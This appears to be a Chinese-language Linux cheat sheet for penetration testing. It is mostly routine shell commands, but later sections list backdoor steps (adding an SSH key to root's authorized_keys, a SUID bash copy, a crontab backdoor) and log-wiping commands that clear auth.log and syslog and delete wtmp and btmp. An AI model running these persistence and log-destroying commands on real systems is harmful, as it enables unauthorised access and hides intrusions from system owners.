# Linux 渗透常用命令速查

## 文件操作

### 基本命令
```bash
ls                  # 列出文件
ls -la              # 详细列出所有文件（包括隐藏文件）
ls -lh              # 人性化显示文件大小
ls -R               # 递归列出目录
cd /path/to/dir     # 切换目录
cd ~                # 切换到主目录
cd ..               # 切换到上级目录
pwd                 # 显示当前目录
mkdir dirname       # 创建目录
mkdir -p dir1/dir2  # 递归创建目录
rm filename         # 删除文件
rm -f filename      # 强制删除文件
rm -rf dirname      # 强制删除目录及内容
cp src dest         # 复制文件
cp -r src dest      # 递归复制目录
mv src dest         # 移动/重命名文件
touch filename      # 创建空文件
cat filename        # 查看文件内容
cat -n filename     # 显示行号查看文件
head -n 10 filename # 查看文件前10行
tail -n 10 filename # 查看文件后10行
tail -f filename    # 实时监控文件变化
less filename       # 分页查看文件
more filename       # 分页查看文件（老式）
```

### 文件权限
```bash
chmod 755 filename  # 设置权限 rwxr-xr-x
chmod 777 filename  # 设置全部权限
chmod +x filename   # 添加执行权限
chmod -x filename   # 移除执行权限
chmod u+r filename  # 给所有者添加读权限
chmod g-w filename  # 给组移除写权限
chmod o-r filename  # 给其他用户移除读权限
chown user:group filename # 更改所有者和组
chown user filename       # 只更改所有者
chgrp group filename      # 只更改组
```

### 文件搜索
```bash
find /path -name "pattern" # 按名称搜索文件
find /path -type f         # 只搜索文件
find /path -type d         # 只搜索目录
find /path -size +100M     # 搜索大于100MB的文件
find /path -mtime -7       # 搜索7天内修改的文件
find /path -exec rm {} \;  # 删除搜索结果
grep "pattern" filename    # 在文件中搜索内容
grep -r "pattern" /path    # 递归搜索目录
grep -i "pattern" filename # 忽略大小写搜索
grep -n "pattern" filename # 显示行号
grep -v "pattern" filename # 反向匹配
grep -A 5 "pattern"        # 显示匹配行后5行
grep -B 5 "pattern"        # 显示匹配行前5行
grep -C 5 "pattern"        # 显示匹配行前后5行
```

---

## 系统信息

```bash
uname -a            # 完整系统信息
uname -r            # 内核版本
uname -m            # 硬件架构
cat /etc/os-release # 发行版信息
cat /proc/cpuinfo   # CPU信息
cat /proc/meminfo   # 内存信息
cat /proc/version   # Linux版本信息
cat /proc/cmdline   # 内核启动参数
free -m             # 内存使用（MB）
free -h             # 内存使用（人性化）
df -h               # 磁盘使用情况
du -sh /path        # 目录大小
top                 # 实时进程监控
htop                # 进程监控(增强版)
ps aux              # 进程列表（详细）
ps aux --sort=-%mem # 按内存排序
ps aux --sort=-%cpu # 按CPU排序
kill -9 pid         # 强制终止进程
killall processname # 终止所有同名进程
pkill processname   # 终止进程（模式匹配）
```

---

## 网络命令

### 基本网络信息
```bash
ifconfig            # 网络接口信息（老式）
ip addr             # 网络接口信息（新版）
ip link             # 网络链路状态
ip route            # 路由表
hostname            # 主机名
hostname -I         # 本机IP地址
```

### 网络测试
```bash
ping ip             # 测试网络连接
ping -c 4 ip        # 发送4个包后停止
traceroute ip       # 路由追踪
mtr ip              # 综合路由追踪
curl url            # 发送HTTP请求
curl -I url         # 只获取响应头
curl -v url         # 详细输出
curl -X POST url -d "data" # POST请求
wget url            # 下载文件
wget -P /path url   # 下载到指定目录
wget -c url         # 断点续传
nc -zv ip port      # 端口扫描（简单）
nc -lvp port        # 监听端口
nc ip port          # 连接端口
```

### 高级端口扫描
```bash
nmap ip             # 基础端口扫描
nmap -sS ip         # SYN扫描（快速）
nmap -sT ip         # TCP连接扫描
nmap -O ip          # 操作系统检测
nmap -sV ip         # 服务版本检测
nmap -p 1-1000 ip   # 指定端口范围
nmap -p 22,80,443 ip # 指定端口列表
nmap -A ip          # 全面扫描
nmap --script vuln ip # 漏洞扫描
```

### 网络服务
```bash
netstat -tlnp       # 端口监听（老式）
ss -tlnp            # 端口监听（新版）
netstat -antp       # 所有TCP连接
ss -antp            # 所有TCP连接（新版）
systemctl status service # 服务状态
systemctl start service  # 启动服务
systemctl stop service   # 停止服务
systemctl enable service # 开机自启
systemctl disable service # 禁用自启
```

---

## 用户管理

```bash
whoami              # 当前用户名
id                  # 用户信息（UID, GID）
id username         # 指定用户信息
su - username       # 切换用户（加载环境）
su username         # 切换用户（不加载环境）
sudo command        # 以root执行命令
sudo -i             # 切换到root shell
useradd username    # 创建用户
useradd -m username # 创建用户并创建主目录
userdel username    # 删除用户
userdel -r username # 删除用户及主目录
groupadd groupname  # 创建组
groupdel groupname  # 删除组
usermod -aG group username # 添加用户到组
passwd username     # 修改密码
passwd              # 修改当前用户密码
```

---

## 压缩解压

```bash
tar -czvf archive.tar.gz dir # 创建压缩包
tar -xzvf archive.tar.gz     # 解压压缩包
tar -tf archive.tar.gz       # 查看压缩包内容
tar -czvf archive.tar.bz2 dir # 创建bz2压缩包
tar -xzvf archive.tar.bz2     # 解压bz2压缩包
zip archive.zip files        # 创建ZIP
unzip archive.zip            # 解压ZIP
unzip archive.zip -d /path   # 解压到指定目录
gzip filename                # 压缩文件
gunzip filename.gz           # 解压文件
bzip2 filename               # 压缩文件（更高压缩率）
bunzip2 filename.bz2         # 解压文件
xz filename                  # 压缩文件（最高压缩率）
unxz filename.xz             # 解压文件
```

---

## 文本处理

```bash
sed 's/old/new/g' filename  # 替换文本（全局）
sed 's/old/new/' filename   # 替换文本（每行第一个）
sed '/pattern/d' filename   # 删除匹配行
sed '/pattern/a new line' filename # 在匹配行后添加
sed '/pattern/i new line' filename # 在匹配行前添加
awk '{print $1}' filename   # 提取第一列
awk '{print $NF}' filename  # 提取最后一列
awk -F: '{print $1}' /etc/passwd # 指定分隔符
awk '/pattern/{print}' filename # 匹配并打印
sort filename               # 排序
sort -r filename            # 反向排序
sort -n filename            # 按数字排序
sort -u filename            # 去重排序
uniq filename               # 去重（需先排序）
uniq -c filename            # 统计重复次数
cut -d: -f1 filename        # 按分隔符截取字段
cut -c 1-10 filename        # 按字符位置截取
tr 'a-z' 'A-Z' filename     # 大小写转换
wc -l filename              # 统计行数
wc -w filename              # 统计单词数
wc -c filename              # 统计字节数
head -n -5 filename         # 去掉最后5行
tail -n +5 filename         # 从第5行开始
paste file1 file2           # 合并文件（并排）
join file1 file2            # 合并文件（按关键字）
```

---

## 安全相关

### 登录和历史
```bash
last                # 登录历史
lastlog             # 用户登录信息
last -5             # 最近5次登录
w                   # 当前登录用户
who                 # 当前登录用户（简单）
history             # 命令历史
history -c          # 清除命令历史
!50                 # 执行历史第50条命令
!!                  # 执行上一条命令
```

### 文件安全
```bash
chattr +i filename  # 锁定文件（不可修改删除）
chattr -i filename  # 解锁文件
chattr +a filename  # 只能追加
chattr -a filename  # 取消追加限制
lsattr filename     # 查看文件属性
md5sum filename     # MD5校验
sha256sum filename  # SHA256校验
openssl md5 filename # MD5校验（OpenSSL）
openssl sha256 filename # SHA256校验（OpenSSL）
```

### 日志分析
```bash
cat /var/log/auth.log    # 认证日志
cat /var/log/syslog      # 系统日志
cat /var/log/apache2/access.log # Apache访问日志
cat /var/log/nginx/access.log   # Nginx访问日志
grep "failed" /var/log/auth.log # 搜索失败登录
grep "Accepted" /var/log/auth.log # 搜索成功登录
grep "root" /var/log/auth.log   # 搜索root登录
```

---

## 定时任务

```bash
crontab -e          # 编辑定时任务
crontab -l          # 查看定时任务
crontab -r          # 删除定时任务

# 格式: * * * * * command
# 分 时 日 月 周
# 示例:
# */5 * * * * command    # 每5分钟
# 0 * * * * command      # 每小时
# 0 2 * * * command      # 每天2点
# 0 2 * * 0 command      # 每周日2点
# 0 2 1 * * command      # 每月1日2点
```

---

## 渗透测试常用命令

### 信息收集
```bash
# 收集网络信息
netdiscover -r 192.168.1.0/24 # ARP扫描
arp -a                         # 查看ARP缓存

# 收集系统信息
cat /etc/passwd                # 用户列表
cat /etc/group                 # 组列表
cat /etc/shadow                # 密码哈希（需root）
cat /etc/sudoers               # sudo配置
ls -la /home/                  # 用户主目录
ls -la /root/                  # root目录（需root）

# 收集网络配置
cat /etc/hosts                 # 主机名映射
cat /etc/resolv.conf           # DNS配置
cat /etc/network/interfaces   # 网络接口配置
cat /proc/net/route            # 路由信息
cat /proc/net/tcp              # TCP连接信息

# 收集服务信息
cat /etc/services              # 服务端口映射
ps aux | grep root             # root进程
```

### 漏洞发现
```bash
# 查找SUID权限文件
find / -perm -4000 -type f 2>/dev/null

# 查找SGID权限文件
find / -perm -2000 -type f 2>/dev/null

# 查找可写目录
find / -writable -type d 2>/dev/null

# 查找敏感文件
find / -name "*.conf" 2>/dev/null
find / -name "*.sql" 2>/dev/null
find / -name "*.bak" 2>/dev/null
find / -name "*.log" 2>/dev/null

# 查找配置文件
cat /etc/php.ini               # PHP配置
cat /etc/mysql/my.cnf          # MySQL配置
cat /etc/apache2/apache2.conf  # Apache配置
cat /etc/nginx/nginx.conf      # Nginx配置
```

### 权限提升
```bash
# 检查sudo权限
sudo -l

# 查看环境变量
echo $PATH
echo $LD_LIBRARY_PATH

# 检查内核版本（用于提权漏洞）
uname -r

# 检查已安装的SUID工具
ls -la /usr/bin/ | grep rws
ls -la /bin/ | grep rws

# 检查定时任务
cat /etc/crontab
ls /etc/cron.*
```

### 后门创建
```bash
# 创建SSH密钥后门
mkdir -p /root/.ssh
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ..." >> /root/.ssh/authorized_keys

# 创建SUID shell
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash

# 创建定时任务后门
echo "* * * * * root /tmp/backdoor.sh" >> /etc/crontab
```

### 日志清除
```bash
# 清除历史记录
history -c
echo "" > ~/.bash_history
echo "" > ~/.history

# 清除日志
echo "" > /var/log/auth.log
echo "" > /var/log/syslog
rm -f /var/log/wtmp
rm -f /var/log/btmp

# 使用logrotate清除
logrotate -f /etc/logrotate.conf
```

---

## 常用快捷键

```bash
Ctrl+C              # 中断当前命令
Ctrl+D              # 退出当前会话/EOF
Ctrl+Z              # 暂停当前进程
Ctrl+A              # 移动到行首
Ctrl+E              # 移动到行尾
Ctrl+U              # 删除行首到光标
Ctrl+K              # 删除光标到行尾
Ctrl+W              # 删除光标前的单词
Ctrl+Y              # 粘贴删除的内容
Ctrl+R              # 搜索命令历史
Ctrl+L              # 清屏
Tab                 # 自动补全
Esc+.               # 粘贴上一条命令的最后参数
!$                  # 上一条命令的最后参数
!-1                 # 上一条命令
```

---

## 常用文件路径

```bash
/etc/passwd         # 用户信息
/etc/group          # 组信息
/etc/shadow         # 密码哈希
/etc/sudoers        # sudo配置
/etc/hosts          # 主机名映射
/etc/resolv.conf    # DNS配置
/etc/network/interfaces # 网络配置
/etc/php.ini        # PHP配置
/etc/mysql/my.cnf   # MySQL配置
/etc/apache2/       # Apache配置目录
/etc/nginx/         # Nginx配置目录
/var/log/           # 日志目录
/var/www/           # Web根目录
/home/              # 用户主目录
/root/              # root主目录
/tmp/               # 临时目录
/proc/              # 进程信息
```

---

## 实用技巧

```bash
# 命令组合
command1 && command2 # 命令1成功后执行命令2
command1 || command2 # 命令1失败后执行命令2
command1 ; command2  # 依次执行两个命令
command1 | command2  # 管道（命令1输出作为命令2输入）
command > file       # 输出重定向到文件
command >> file      # 追加输出到文件
command 2> file      # 错误输出重定向到文件
command 2>&1         # 错误输出合并到标准输出
(command1; command2) # 子shell执行

# 后台运行
command &            # 后台运行
nohup command &      # 后台运行（断开连接后继续）
screen               # 终端复用器
tmux                 # 终端复用器（更好）

# 文件编辑
vi filename          # 编辑文件（Vi编辑器）
vim filename        # 编辑文件（Vim编辑器）
nano filename       # 编辑文件（简单编辑器）
```

---

## 渗透测试流程命令总结

```bash
# 信息收集
nmap -sV -T4 target_ip
netdiscover -r 192.168.1.0/24
whois target.com
dig target.com

# 漏洞扫描
nikto -h target_ip
dirb http://target_ip
gobuster dir -u http://target_ip -w wordlist.txt

# 漏洞利用
sqlmap -u "http://target_ip/vuln.php?id=1"
msfconsole
exploit/multi/http/web_delivery

# 权限提升
find / -perm -4000 -type f 2>/dev/null
sudo -l
uname -r

# 持久化
echo "ssh-rsa ..." >> /root/.ssh/authorized_keys
cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash

# 清理痕迹
history -c
echo "" > /var/log/auth.log
```